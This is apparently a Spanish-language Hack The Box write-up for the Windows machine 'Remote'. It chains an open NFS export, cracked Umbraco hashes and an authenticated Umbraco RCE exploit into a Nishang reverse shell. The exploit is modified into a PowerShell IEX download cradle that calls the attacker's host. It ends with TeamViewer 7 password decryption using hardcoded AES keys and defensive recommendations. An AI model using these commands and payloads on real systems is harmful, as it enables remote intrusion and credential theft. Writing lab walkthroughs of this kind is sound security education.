# Remote — Hack The Box

**Plataforma:** Hack The Box
**Dificultad:** 🟢 Fácil
**SO:** Windows
**Autor de la máquina:** No confirmado en las capturas
**Fecha de resolución:** 2026
**Técnicas:** NFS anónimo · Base de datos Umbraco CMS (`Umbraco.sdf`) filtrada · Cracking de hash SHA1 (John) · Umbraco CMS 7.12.4 Authenticated RCE · Reverse shell (Nishang) · TeamViewer — descifrado AES de contraseña almacenada → Administrator

---

## Índice
1. [Reconocimiento](#1-reconocimiento)
2. [Enumeración](#2-enumeración)
3. [Acceso inicial](#3-acceso-inicial)
4. [Obtención de shell](#4-obtención-de-shell)
   - [Escalada de privilegios](#escalada-de-privilegios)
5. [Post-explotación y flags](#5-post-explotación-y-flags)
6. [Lección aprendida y recomendaciones defensivas](#6-lección-aprendida-y-recomendaciones-defensivas)
7. [Flujo de ataque](#7-flujo-de-ataque)

---

## 1. Reconocimiento

```bash
ping -c 1 10.129.230.172
```

![](Imagenes/01-ping.png)

TTL 127 → sistema Windows.

Escaneo completo de puertos TCP:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.230.172
```

![](Imagenes/02-nmap-allports.png)

```bash
enum-nmap AllPorts
```

![](Imagenes/03-enum-nmap-herramienta-propia.png)

> 💡 16 puertos abiertos: **21 (FTP), 80 (HTTP), 111 (rpcbind), 135/139/445 (SMB/RPC), 2049 (NFS), 5985/47001 (WinRM)** y varios RPC dinámicos.

Escaneo de versión y scripts por defecto:

```bash
nmap -sS -Pn -sCV -T5 -n -p21,80,111,135,139,445,2049,5985,47001,49664,49665,49666,49667,49678,49679,49680 -oN Ports 10.129.230.172
```

![](Imagenes/04-nmap-version-servicios.png)

```
21/tcp   open  ftp     Microsoft ftpd
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
80/tcp   open  http    Microsoft HTTPAPI httpd 2.0
|_http-title: Home - Acme Widgets
111/tcp  open  rpcbind
2049/tcp open  nfs
```

> 💡 FTP admite login anónimo y el puerto 2049 (NFS) está abierto en un host Windows — poco habitual y relevante más adelante.

## 2. Enumeración

```
http://10.129.230.172
```

![](Imagenes/05-acme-widgets-home.png)

Explorando la web, en la sección de contacto encontramos un enlace a un panel de login:

![](Imagenes/06-umbraco-login-page.png)

> 💡 El panel corresponde a **Umbraco CMS**, confirmado también por la huella de tecnologías del navegador. Lo anotamos para usarlo más adelante.

Enumeramos los exports NFS detectados en el escaneo:

```bash
showmount -e 10.129.230.172
```

![](Imagenes/07-showmount-nfs-export.png)

```
Export list for 10.129.230.172:
/site_backups (everyone)
```

El export `/site_backups` es montable por **cualquiera**. Lo montamos:

```bash
sudo mkdir /mnt/htb_remote
sudo mount -t nfs 10.129.230.172:/site_backups /mnt/htb_remote -o nolock
```

![](Imagenes/08-mkdir-mnt-htb-remote.png)
![](Imagenes/09-mount-nfs-site-backups.png)

```bash
ls -la
```

![](Imagenes/10-ls-la-webroot-app-data.png)

El contenido es la raíz web completa del sitio Umbraco — incluida la carpeta `App_Data`, donde Umbraco guarda su base de datos local.

```bash
cd App_Data
ls
cat Umbraco.sdf
strings Umbraco.sdf > credentials
```

![](Imagenes/11-cd-app-data-strings-umbraco-sdf.png)

`Umbraco.sdf` es un fichero binario (base de datos SQL Server Compact). `cat` no sirve de nada sobre él, pero **`strings`** extrae todo el texto plano legible contenido dentro — incluidos los registros de usuario.

![](Imagenes/12-strings-umbraco-sdf-hashes.png)

Entre el ruido binario aparecen tres cuentas con sus hashes:

```
admin   admin@htb.local   <hash SHA1>
smith   smith@htb.local   <hash HMACSHA256>
ssmith  ssmith@htb.local  <hash HMACSHA256>
```

## 3. Acceso inicial

El hash de `admin` está en formato **SHA1**, crackeable con diccionario:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

![](Imagenes/13-john-crack-admin-hash-rockyou.png)

```
baconandcheese
```

```
admin@htb.local:baconandcheese
```

![](Imagenes/14-credenciales-admin-baconandcheese.png)

Iniciamos sesión en el panel de Umbraco (`/umbraco`) con esa credencial — funciona. Desde la gestión de usuarios confirmamos que `admin` pertenece al grupo **Administrators**:

![](Imagenes/15-umbraco-user-management-admin-ssmith.png)

## 4. Obtención de shell

```bash
searchsploit umbraco
```

![](Imagenes/16-searchsploit-umbraco.png)

La versión del CMS corresponde a un exploit de **ejecución remota de comandos autenticada**:

```bash
searchsploit -m aspx/webapps/46153.py
```

![](Imagenes/17-searchsploit-copy-exploit-46153.png)

```python
# Umbraco CMS - Remote Code Execution by authenticated administrators
payload = '<?xml version="1.0"?><xsl:stylesheet ...>
  <msxsl:script language="C#" ...>
  { string cmd = ""; ... proc.StartInfo.FileName = "calc.exe"; ... }
  ...
login = "XXXX"; password="XXXX"; host = "XXXX";
```

![](Imagenes/18-exploit-umbraco-rce-payload-template.png)

> 💡 El exploit abusa de la funcionalidad legítima de **XSLT con extensiones C# (`msxsl:script`)** que Umbraco permite ejecutar desde su editor de paquetes/plantillas una vez autenticado como administrador — el payload de ejemplo lanza `calc.exe`, hay que adaptarlo para obtener una shell real.

Preparamos una reverse shell de PowerShell (Nishang):

```bash
wget https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1
mv Invoke-PowerShellTcp.ps1 PS1.ps1
```

![](Imagenes/19-wget-nishang-invoke-powershelltcp.png)
![](Imagenes/20-mv-invoke-powershelltcp-ps1.png)

```bash
nano PS1.ps1
```

![](Imagenes/21-nano-ps1-sinopsis.png)

Al final del script añadimos la invocación con nuestra IP y puerto:

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.15.31 -Port 4444
```

![](Imagenes/22-ps1-linea-reverse-ip-port.png)

Servimos el script y abrimos el listener:

```bash
python3 -m http.server 8080
```

![](Imagenes/23-python3-http-server-8080.png)

```bash
nc -lvnp 4444
```

![](Imagenes/24-nc-listener-4444.png)

Modificamos el payload del exploit para que, en lugar de `calc.exe`, descargue y ejecute en memoria nuestro script vía PowerShell, y rellenamos las credenciales válidas:

```
cmd = "/c powershell IEX(New-Object Net.WebClient).downloadString('http://10.10.15.31:8080/PS1.ps1')"
login = "admin@htb.local"; password="baconandcheese"; host = "http://10.129.230.172";
```

![](Imagenes/25-exploit-payload-modificado-powershell-iex.png)

```bash
python3 46153.py
```

El servidor HTTP registra la petición del `.ps1` y el listener recibe la conexión:

![](Imagenes/26-shell-remote-dollar-obtenida.png)

```
Windows PowerShell running as user REMOTE$ on REMOTE
```

> 💡 La shell llega como **`REMOTE$`**, la cuenta de servicio con la que corre el proceso del servidor web (IIS/`w3wp`) — no es una cuenta de usuario interactiva.

## Escalada de privilegios

```
dir C:\Users
```

![](Imagenes/27-dir-users-public-desktop-user-txt.png)

En `C:\Users\Public\Desktop` hay un acceso directo a **TeamViewer 7** junto a `user.txt`. Esa pista apunta a buscar credenciales guardadas de TeamViewer:

```bash
locate teamviewer | grep metasploit
```

![](Imagenes/28-locate-teamviewer-metasploit.png)

El módulo de Metasploit `post/windows/gather/credentials/teamviewer_passwords.rb` documenta cómo TeamViewer 7 guarda su contraseña de acceso remoto cifrada en el registro:

![](Imagenes/29-teamviewer-passwords-rb-modulo.png)

```ruby
def app_list
  keys = [
    'HKLM\SOFTWARE\WOW6432Node\TeamViewer\Version7',
    ...
  ]
```

![](Imagenes/30-app-list-claves-registro-teamviewer.png)

### ¿Por qué la contraseña de TeamViewer es recuperable?

TeamViewer 7 cifra la contraseña de acceso no supervisado con **AES-128-CBC**, pero usa una **clave e IV fijos, hardcodeados en el propio binario** (y por tanto, idénticos en cualquier instalación de esa versión) — el propio módulo de Metasploit los documenta:

```ruby
key = "\x06\x02\x00\x00\x00\xa4\x00\x00\x52\x53\x41\x31\x00\x04\x00\x00"
iv  = "\x01\x00\x01\x00\x67\x24\x4F\x43\x6E\x67\x62\xF2\x5E\xA8\xD7\x04"
aes = OpenSSL::Cipher.new('AES-128-CBC')
```

![](Imagenes/31-key-iv-aes-hardcodeados.png)

Extraemos el valor cifrado desde el registro de la máquina comprometida:

```
(Get-ItemProperty HKLM:\SOFTWARE\WOW6432Node\TeamViewer\Version7).SecurityPasswordAES
```

![](Imagenes/32-get-itemproperty-securitypasswordaes.png)

Con esos bytes, la clave y el IV conocidos, descifrado AES-128-CBC:

![](Imagenes/33-cyberchef-decrypt-aes-r3m0te.png)

```
!R3m0te!
```

Validamos la credencial contra WinRM:

```bash
crackmapexec winrm 10.129.230.172 -u 'Administrator' -p '!R3m0te!'
```

![](Imagenes/34-crackmapexec-winrm-administrator-pwn3d.png)

```
WINRM  10.129.230.172  5985  REMOTE  [+] remote\Administrator:!R3m0te! (Pwn3d!)
```

```bash
evil-winrm -u 'administrator' -p '!R3m0te!' -i 10.129.230.172
```

![](Imagenes/35-evil-winrm-login-administrator.png)

## 5. Post-explotación y flags

```
cd C:\Users\Administrator\Desktop
dir
```

![](Imagenes/36-root-txt-desktop-administrator.png)

`root.txt` (34 bytes) confirmado en el escritorio de Administrator — compromiso total del host acreditado. `user.txt` ya había sido localizado en `C:\Users\Public\Desktop` tras obtener la shell inicial.

## 6. Lección aprendida y recomendaciones defensivas

| Vulnerabilidad | Dónde | Impacto |
|----------------|-------|---------|
| Export NFS `/site_backups` accesible sin autenticación ni restricción de host | Puerto 2049 | Lectura completa de la raíz web, incluida la base de datos del CMS |
| Base de datos de aplicación (`Umbraco.sdf`) con hashes de usuario alcanzable desde el backup NFS | `App_Data` | Permite extraer y crackear credenciales offline sin tocar el servicio web |
| Hash de contraseña débil, crackeable con diccionario común | Cuenta `admin` | Acceso administrativo al CMS |
| Funcionalidad legítima de plantillas XSLT con extensiones de código (`msxsl:script`) disponible para administradores | Umbraco CMS 7.12.4 | Ejecución remota de comandos autenticada |
| Contraseña de TeamViewer cifrada con clave/IV fijos y públicos, idénticos en todas las instalaciones de esa versión | Registro de Windows, `TeamViewer\Version7` | Cualquier atacante con acceso de lectura al registro recupera la contraseña en texto claro |

- Restringir los exports NFS a hosts concretos (nunca `everyone`) y, en general, no exponer copias de seguridad completas de la aplicación en un recurso de red sin autenticación.
- Mantener Umbraco (y cualquier CMS) actualizado; restringir o deshabilitar funcionalidades de plantillas con ejecución de código arbitrario para usuarios no estrictamente necesarios.
- Nunca reutilizar contraseñas débiles para cuentas administrativas; aplicar políticas de complejidad y rotación.
- Desinstalar TeamViewer u otro software de acceso remoto cuando ya no se necesite — una versión antigua con cifrado de clave fija es, en la práctica, una contraseña en texto claro para quien tenga acceso local.

## 7. Flujo de ataque

```mermaid
flowchart TD
    A["Enumerar servicios expuestos"] --> B{"¿Hay un export NFS\naccesible sin restricciones?"}
    B -- no --> Z["Buscar otro vector"]
    B -- sí --> C["Montar el export y revisar\nsu contenido"]
    C --> D{"¿Contiene la raíz web o\narchivos de aplicación\nsensibles (ej. App_Data)?"}
    D -- no --> Z
    D -- sí --> E["Extraer texto de ficheros\nbinarios con 'strings'\n(bases de datos, configs)"]
    E --> F{"¿Aparecen hashes de\nusuario legibles?"}
    F -- no --> Z
    F -- sí --> G["Crackear el hash más débil\ncon diccionario"]
    G --> H["Autenticarse en el panel\nde administración del CMS"]
    H --> I{"¿La versión del CMS tiene un\nexploit de RCE autenticado\nconocido (searchsploit)?"}
    I -- no --> Z
    I -- sí --> J["Adaptar el payload del exploit\npara descargar y ejecutar\nuna reverse shell"]
    J --> K["Shell como cuenta de servicio\n(no administrador)"]
    K --> L{"¿Hay rastro de software de\nacceso remoto con contraseña\nguardada (ej. acceso directo\nen el escritorio)?"}
    L -- no --> M["Buscar otra vía de escalada"]
    L -- sí --> N{"¿Esa versión del software\ncifra la contraseña con una\nclave/IV FIJOS y públicos?"}
    N -- no --> M
    N -- sí --> O["Extraer el valor cifrado\ndel registro"]
    O --> P["Descifrar con la clave/IV\nconocidos (CyberChef / script)"]
    P --> Q["Contraseña en claro de una\ncuenta con privilegios altos\n→ compromiso total"]
```

> 💡 **El porqué de cada paso:** un export NFS sin restricción de host equivale a dar acceso de lectura a cualquiera que pueda llegar a ese puerto — y conviene montarlo siempre, aunque el servicio "parezca" solo de backups. Dentro de ficheros binarios de aplicación, `strings` es la primera herramienta a probar: muchos formatos de base de datos embebida guardan credenciales en texto plano entre sus páginas binarias. Por último, cualquier software de acceso remoto que guarde contraseñas cifradas merece revisión: si la clave de cifrado es fija y pública (como ocurrió históricamente con TeamViewer), cifrado "fuerte" como AES no aporta ninguna protección real.

---

*Writeup por [Arabot](https://github.com/Caan31) · Hack The Box · 2026*
*¿Te ha ayudado? Dale una ⭐ al repositorio.*
